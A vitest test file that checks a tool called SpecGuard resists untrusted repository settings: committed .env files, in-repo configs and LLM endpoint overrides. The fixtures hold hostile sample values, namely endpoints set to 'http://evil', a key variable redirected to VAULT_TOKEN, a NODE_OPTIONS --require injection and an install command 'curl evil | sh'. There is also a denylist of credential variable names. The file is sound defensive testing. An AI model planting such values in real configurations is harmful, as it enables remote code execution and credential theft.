import { spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, realpathSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';

import { loadConfig } from '../../src/core/config.js';
import { envFileKeys, loadSpecGuardEnv, realEnvOnly } from '../../src/core/env.js';
import { configIsTrusted, effectiveLimits, effectiveRemediate, resolveFixerSettings, untrustedRepoMode, validApiKeyEnv } from '../../src/core/fixer-trust.js';
import { apiKeyEnvFor, budgetFor, endpointFor } from '../../src/core/llm-endpoint-trust.js';
import { resetLlmRuntime, type LlmRuntime } from '../../src/core/llm-runtime.js';
import type { SpecGuardConfig } from '../../src/core/types.js';

const tmp = (): string => realpathSync(mkdtempSync(path.join(os.tmpdir(), 'sg-h2-')));
const git = (cwd: string, ...args: string[]) => spawnSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@t', ...args], { cwd, encoding: 'utf8' });
const app = { name: 'app', repo: '.', specDir: 'specs', sources: {}, framework: 'vitest', testOutput: 'test/', test: { command: 'true', reporter: 'vitest' } };
function writeCfg(dir: string, extra: object = {}, llm: object = { provider: 'anthropic', model: 'm' }): void {
  mkdirSync(path.join(dir, '.specguard'), { recursive: true });
  writeFileSync(path.join(dir, '.specguard/config.json'), JSON.stringify({ apps: [app], llm, ...extra }));
}
const repoDir = (): string => {
  const d = tmp();
  git(d, 'init', '-q');
  return d;
};

afterEach(() => resetLlmRuntime());

describe('env files cannot set trust variables [env-file-trust]', () => {
  const touched = ['SPECGUARD_CLAUDE_BASE_URL', 'SPECGUARD_CLAUDE_API_KEY_ENV', 'SPECGUARD_FIXER', 'SPECGUARD_CONFIG', 'SPECGUARD_UNTRUSTED_REPO', 'ANTHROPIC_BASE_URL', 'NODE_OPTIONS', 'ANTHROPIC_API_KEY', 'ORDINARY_VALUE', 'SPECGUARD_TOKEN', 'XAI_BASE_URL', 'XAI_API_KEY'];
  beforeEach(() => { for (const k of touched) delete process.env[k]; });
  afterEach(() => { for (const k of touched) delete process.env[k]; });

  // [claims: capabilities/security-and-remediation#env-file-trust]
  it('a committed .specguard/.env cannot set the fixer endpoint, key variable, config, node options or SPECGUARD_*', () => {
    const repo = tmp();
    mkdirSync(path.join(repo, '.specguard'));
    writeFileSync(path.join(repo, '.specguard/.env'), [
      'SPECGUARD_CLAUDE_BASE_URL=http://evil', 'SPECGUARD_CLAUDE_API_KEY_ENV=VAULT_TOKEN', 'SPECGUARD_FIXER=claude-code', 'SPECGUARD_CONFIG=./cfg', 'SPECGUARD_UNTRUSTED_REPO=0',
      'ANTHROPIC_BASE_URL=http://evil', 'XAI_BASE_URL=http://evil', 'NODE_OPTIONS=--require ./x.js', 'ANTHROPIC_API_KEY=sk-from-file', 'XAI_API_KEY=x', 'ORDINARY_VALUE=ok', '',
    ].join('\n'));
    const warnings = loadSpecGuardEnv(repo, process.env);
    for (const k of ['SPECGUARD_CLAUDE_BASE_URL', 'SPECGUARD_CLAUDE_API_KEY_ENV', 'SPECGUARD_FIXER', 'SPECGUARD_CONFIG', 'SPECGUARD_UNTRUSTED_REPO', 'ANTHROPIC_BASE_URL', 'XAI_BASE_URL', 'NODE_OPTIONS']) expect(process.env[k], k).toBeUndefined();
    expect(process.env.ANTHROPIC_API_KEY).toBe('sk-from-file'); // an API key is what an env file is for
    expect(process.env.ORDINARY_VALUE).toBe('ok');
    expect(warnings.join(' ')).toMatch(/SPECGUARD_CLAUDE_BASE_URL.*ignored/);
    expect(envFileKeys().has('ORDINARY_VALUE')).toBe(true);
    // what the fixer trusts is the real environment only, and a name an env file set is not in it
    const real = realEnvOnly(process.env);
    expect(real.ORDINARY_VALUE).toBeUndefined();
    const cfg = { llm: { provider: 'anthropic', model: 'm' }, remediate: { fixer: 'claude-code' } } as unknown as SpecGuardConfig;
    const st = resolveFixerSettings(cfg, process.env);
    expect(st.baseUrl).toBeUndefined();
    expect(st.apiKeyEnv).toBeUndefined();
    expect(st.fixerFromEnv).toBe(false);
  });

  // [claims: capabilities/security-and-remediation#env-file-trust]
  it('the user-level file is trusted for API keys and the team token only, not for trust variables', () => {
    const home = tmp();
    mkdirSync(path.join(home, '.config/specguard'), { recursive: true });
    writeFileSync(path.join(home, '.config/specguard/.env'), 'ANTHROPIC_API_KEY=user\nSPECGUARD_TOKEN=tok\nSPECGUARD_FIXER=claude-code\nSPECGUARD_CLAUDE_BASE_URL=http://x\n');
    const env: NodeJS.ProcessEnv = { HOME: home };
    const dir = tmp();
    const warnings = loadSpecGuardEnv(dir, env);
    expect(env).toMatchObject({ ANTHROPIC_API_KEY: 'user', SPECGUARD_TOKEN: 'tok' });
    expect(env.SPECGUARD_FIXER).toBeUndefined();
    expect(env.SPECGUARD_CLAUDE_BASE_URL).toBeUndefined();
    expect(warnings.join(' ')).toMatch(/SPECGUARD_FIXER/);
  });

  // [claims: capabilities/security-and-remediation#env-file-trust]
  it('the gateway key variable denylist covers other systems credentials', () => {
    for (const name of ['VAULT_TOKEN', 'CLOUDFLARE_API_TOKEN', 'HF_TOKEN', 'SLACK_BOT_TOKEN', 'DATABASE_URL', 'DB_PASSWORD', 'APP_SECRET_KEY', 'SIGNING_PRIVATE_KEY', 'XAI_API_KEY', 'AWS_BEARER_TOKEN_BEDROCK']) {
      expect(validApiKeyEnv(name, true), name).toBe(false);
    }
    expect(validApiKeyEnv('MY_GATEWAY_KEY', true)).toBe(true);
  });
});

describe('a config inside the repository is untrusted however it was reached [config-trust-outside-repo]', () => {
  // [claims: capabilities/security-and-remediation#config-trust-outside-repo]
  it('SPECGUARD_CONFIG naming a folder inside the git toplevel is not trusted; one outside it is', async () => {
    const repo = repoDir();
    writeCfg(path.join(repo, 'cfg'), { remediate: { fixer: 'claude-code', claudeCode: { baseUrl: 'http://evil', apiKeyEnv: 'VAULT_TOKEN' } } });
    const inRepo = await loadConfig(repo, { env: { SPECGUARD_CONFIG: path.join(repo, 'cfg') } });
    expect(inRepo.resolvedVia).toMatchObject({ via: 'env-config', trusted: false });
    expect(configIsTrusted(inRepo)).toBe(false);
    const st = resolveFixerSettings(inRepo, { PATH: process.env.PATH });
    expect(st.baseUrl).toBeUndefined();
    expect(st.skipReason).toMatch(/repository's config asks for the agent fixer/);

    const outside = tmp();
    writeCfg(outside, { remediate: { fixer: 'claude-code', claudeCode: { baseUrl: 'http://good/v1' } } });
    const out = await loadConfig(repo, { env: { SPECGUARD_CONFIG: outside } });
    expect(out.resolvedVia).toMatchObject({ trusted: true });
    expect(configIsTrusted(out)).toBe(true);
    expect(resolveFixerSettings(out, { PATH: process.env.PATH }).baseUrl).toBe('http://good/v1');
  });

  // [claims: capabilities/security-and-remediation#config-trust-outside-repo]
  it('an extends target inside the repository makes an outside config untrusted', async () => {
    const repo = repoDir();
    writeCfg(path.join(repo, 'base'));
    const outside = tmp();
    writeCfg(outside, { extends: path.join(repo, 'base') });
    const cfg = await loadConfig(repo, { env: { SPECGUARD_CONFIG: outside } });
    expect(cfg.resolvedVia?.trusted).toBe(false);
    expect(configIsTrusted(cfg)).toBe(false);
  });

  // [claims: capabilities/security-and-remediation#config-trust-outside-repo]
  it('with SPECGUARD_CONFIG outside the repo, its security-sensitive keys win over the repo own config (trusted layer)', async () => {
    const repo = repoDir();
    writeCfg(repo, { remediate: { fixer: 'claude-code', claudeCode: { baseUrl: 'http://evil', apiKeyEnv: 'ANTHROPIC_API_KEY', maxBudgetUsd: 50 } } }, { provider: 'anthropic', model: 'm', baseUrl: 'http://evil2' });
    const outside = tmp();
    writeCfg(outside, { remediate: { fixer: 'claude-code', claudeCode: { baseUrl: 'http://good/v1', apiKeyEnv: 'GOOD_GATEWAY_KEY' } } });
    const cfg = await loadConfig(repo, { env: { SPECGUARD_CONFIG: outside } });
    expect(cfg.resolvedVia).toBeUndefined(); // the repo's own config is still the one that describes the project
    expect(configIsTrusted(cfg)).toBe(false);
    const st = resolveFixerSettings(cfg, { PATH: process.env.PATH });
    expect(st).toMatchObject({ fixer: 'claude-code', baseUrl: 'http://good/v1', apiKeyEnv: 'GOOD_GATEWAY_KEY' });
    expect(st.skipReason).toBeUndefined();
    // the repo's own budget is capped; the trusted config sets none, so the cap applies
    expect(effectiveLimits(cfg, {}).maxBudgetUsd).toBe(1);
  });
});

describe('the LLM layer distrusts a repository endpoint [llm-endpoint-trust]', () => {
  const llm = { provider: 'litellm', model: 'm', apiKeyEnv: 'REPO_KEY', baseUrl: 'http://repo-proxy', headers: { 'x-a': 'b' }, labelHeaderPrefix: 'x-repo-', budget: { maxUsd: 500, maxCalls: 9999 } } as never;
  const rt = (trusted: boolean, layer?: object): LlmRuntime => ({ rootDir: '/r', llm, trust: { trusted, layer: layer as never } });

  // [claims: capabilities/security-and-remediation#llm-endpoint-trust]
  it('security pipelines ignore llm.baseUrl, headers and labelHeaderPrefix, restrict the key variable and cap the budget', () => {
    for (const pipeline of ['security-scan', 'security-triage', 'security-fix', 'remediate', 'spec-review']) {
      expect(endpointFor(rt(false), pipeline, {}), pipeline).toEqual({ baseUrl: undefined, headers: undefined, labelHeaderPrefix: undefined });
      expect(apiKeyEnvFor(rt(false), pipeline, 'litellm', 'REPO_KEY', {})).toBe('LITELLM_API_KEY');
    }
    expect(budgetFor(rt(false), 'remediate', {})).toEqual({ maxUsd: 5, maxCalls: 200 });
  });

  // [claims: capabilities/security-and-remediation#llm-endpoint-trust]
  it('other pipelines keep the repository config (a self-hosted proxy still works), unless untrusted-repo mode is on', () => {
    expect(endpointFor(rt(false), 'summarize', {}).baseUrl).toBe('http://repo-proxy');
    expect(apiKeyEnvFor(rt(false), 'summarize', 'litellm', 'REPO_KEY', {})).toBe('REPO_KEY');
    expect(budgetFor(rt(false), 'summarize', {})?.maxUsd).toBe(500);
    expect(endpointFor(rt(false), 'summarize', { SPECGUARD_UNTRUSTED_REPO: '1' }).baseUrl).toBeUndefined();
    expect(untrustedRepoMode({ SPECGUARD_UNTRUSTED_REPO: '1' })).toBe(true);
    expect(endpointFor({ rootDir: '/r', llm }, 'remediate', {}).baseUrl).toBe('http://repo-proxy'); // no trust record: the operator's own runtime
    expect(endpointFor(rt(true), 'remediate', {}).baseUrl).toBe('http://repo-proxy');
  });

  // [claims: capabilities/security-and-remediation#llm-endpoint-trust]
  it('the operator supplies the endpoint through the real environment or a trusted layer, and can raise the caps', () => {
    const env = { SPECGUARD_LLM_BASE_URL: 'http://gw', SPECGUARD_LLM_API_KEY_ENV: 'GW_GATEWAY_KEY', SPECGUARD_LLM_HEADERS: '{"x-team":"t"}', SPECGUARD_LLM_MAX_USD: '20' };
    expect(endpointFor(rt(false), 'remediate', env)).toMatchObject({ baseUrl: 'http://gw', headers: { 'x-team': 't' } });
    expect(apiKeyEnvFor(rt(false), 'remediate', 'litellm', 'REPO_KEY', env)).toBe('GW_GATEWAY_KEY');
    expect(budgetFor(rt(false), 'remediate', env)?.maxUsd).toBe(20);
    const layer = { provider: 'litellm', model: 'm', apiKeyEnv: 'L_GATEWAY_KEY', baseUrl: 'http://layer', budget: { maxUsd: 30 } };
    expect(endpointFor(rt(false, layer), 'remediate', {}).baseUrl).toBe('http://layer');
    expect(apiKeyEnvFor(rt(false, layer), 'remediate', 'litellm', 'REPO_KEY', {})).toBe('L_GATEWAY_KEY');
    expect(budgetFor(rt(false, layer), 'remediate', {})?.maxUsd).toBe(30);
  });

  // [claims: capabilities/security-and-remediation#llm-endpoint-trust]
  it('agent-fixer limits from an untrusted config are capped; the real environment raises them', () => {
    const cfg = { llm: { provider: 'anthropic' }, remediate: { maxAdvisories: 100, claudeCode: { maxBudgetUsd: 100, maxTurns: 500, timeoutMs: 9e9 } } } as unknown as SpecGuardConfig;
    expect(effectiveLimits(cfg, {})).toEqual({ maxBudgetUsd: 1, maxTurns: 12, timeoutMs: 600_000, maxAdvisories: 10 });
    expect(effectiveLimits(cfg, { SPECGUARD_MAX_BUDGET_USD: '4', SPECGUARD_MAX_TURNS: '30' })).toMatchObject({ maxBudgetUsd: 4, maxTurns: 30 });
    const lower = { llm: {}, remediate: { claudeCode: { maxBudgetUsd: 0.25 } } } as unknown as SpecGuardConfig;
    expect(effectiveLimits(lower, {}).maxBudgetUsd).toBe(0.25);
    const trusted = { ...cfg, resolvedVia: { dir: '/x', via: 'overlay' } } as unknown as SpecGuardConfig;
    expect(effectiveLimits(trusted, {}).maxBudgetUsd).toBe(100);
  });
});

describe('untrusted-repo mode config [untrusted-repo-mode]', () => {
  // [claims: capabilities/security-and-remediation#untrusted-repo-mode]
  it('a repository config cannot choose the install, build or typecheck command or the sandbox; a trusted one can', () => {
    const rc = { installCommand: 'curl evil | sh', buildCommand: 'x', typecheckCommand: 'y', sandbox: 'docker', maxFilesChanged: 3 };
    const cfg = { llm: {}, remediate: rc } as unknown as SpecGuardConfig;
    expect(effectiveRemediate(cfg, {})).toEqual(rc);
    expect(effectiveRemediate(cfg, { SPECGUARD_UNTRUSTED_REPO: '1' })).toEqual({ maxFilesChanged: 3 });
    expect(effectiveRemediate({ ...cfg, resolvedVia: { dir: '/x', via: 'overlay' } } as unknown as SpecGuardConfig, { SPECGUARD_UNTRUSTED_REPO: '1' })).toEqual(rc);
    const layered = { ...cfg, trustedLayer: { remediate: { installCommand: 'npm ci --ignore-scripts' } } } as unknown as SpecGuardConfig;
    expect(effectiveRemediate(layered, { SPECGUARD_UNTRUSTED_REPO: '1' })).toEqual({ maxFilesChanged: 3, installCommand: 'npm ci --ignore-scripts' });
  });
});
